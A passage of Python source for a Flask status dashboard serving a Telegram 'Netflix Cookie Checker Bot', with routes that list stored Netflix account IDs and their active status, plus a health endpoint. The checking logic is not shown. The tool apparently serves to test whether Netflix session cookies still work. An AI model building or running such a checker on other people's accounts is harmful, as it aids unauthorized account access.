        try:
            loop.close()
        except:
            pass
        logger.info("🛑 Bot stopped")


# Flask Routes
@app_flask.route("/", methods=["GET"])
def index():
    bot_status = "🟢 Running" if application else "🔴 Stopped"

    # Obtener cuentas de la BD para mostrarlas en la web
    accounts = get_all_accounts_from_db()

    # Construir HTML de la tabla de cuentas
    table_rows = ""
    if accounts:
        for acc in accounts:
            acc_id, acc_id_val, acc_status = acc
            status_color = "#d4edda" if acc_status == 'Active' else "#f8d7da"
            table_rows += f"<tr style='background-color:{status_color};'><td>{acc_id}</td><td>{acc_id_val[:10]}...</td><td>{acc_status}</td></tr>\n"
    else:
        table_rows = "<tr><td colspan='3'>No hay cuentas guardadas aún.</td></tr>"

    return f"""
    <html>
        <head>
            <title>Netflix Cookie Checker Bot</title>
            <style>
                body {{ font-family: Arial; margin: 40px; background-color: #f5f5f5; }}
                .container {{ background: white; padding: 30px; border-radius: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); max-width: 800px; margin: auto; }}
                .status {{ padding: 20px; border-radius: 5px; margin: 20px 0; }}
                .running {{ background-color: #d4edda; color: #155724; }}
                .stopped {{ background-color: #f8d7da; color: #721c24; }}
                h1 {{ color: #333; text-align: center; }}
                a {{ color: #007bff; text-decoration: none; }}
                a:hover {{ text-decoration: underline; }}
                table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
                th, td {{ padding: 10px; border: 1px solid #ddd; text-align: left; }}
                th {{ background-color: #f2f2f2; }}
            </style>
        </head>
        <body>
            <div class="container">
                <h1>✅ Netflix Cookie Checker Bot</h1>
                <div class="status {'running' if application else 'stopped'}">
                    <p><b>Bot Status:</b> {bot_status}</p>
                    <p><b>BOT_TOKEN:</b> {'✅ Set' if BOT_TOKEN else '❌ Not Set'}</p>
                    <p><b>BOT_link: <a href="https://t.me/Cook2linkbot">Redirect</a></b></p>
                    <p><b>Port:</b> {PORT}</p>
                </div>

                <h3>📂 Mis Cuentas Guardadas (Base de Datos)</h3>
                <table>
                    <thead>
                        <tr>
                            <th>ID</th>
                            <th>Netflix ID</th>
                            <th>Estado</th>
                        </tr>
                    </thead>
                    <tbody>
                        {table_rows}
                    </tbody>
                </table>

                <hr>
                <p style="text-align:center"><a href="/health">Check Health</a></p>
            </div>
        </body>
    </html>
    """, 200


@app_flask.route("/health", methods=["GET"])
def health():
    status = "healthy" if application else "unhealthy"
    return {
        "status": status,
        "bot_running": application is not None,
        "bot_token_set": bool(BOT_TOKEN),
        "timestamp": time.time()
    }, 200 if application else 503


if __name__ == "__main__":
    logger.info(f"\n📌 PORT: {PORT}")
    logger.info(f"📌 BOT_TOKEN: {'✅ SET' if BOT_TOKEN else '❌ NOT SET'}\n")

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN environment variable is not set!")
        sys.exit(1)

    # Start bot in background thread
    bot_thread = Thread(target=run_bot_in_thread, daemon=False)
    bot_thread.start()

    # Wait for bot to initialize
    time.sleep(5)

    # Run Flask
    logger.info(f"🚀 Starting Flask server on port {PORT}\n")

    try:
        app_flask.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False, threaded=True)
    except KeyboardInterrupt:
        logger.info("🛑 Keyboard interrupt")
        sys.exit(0)
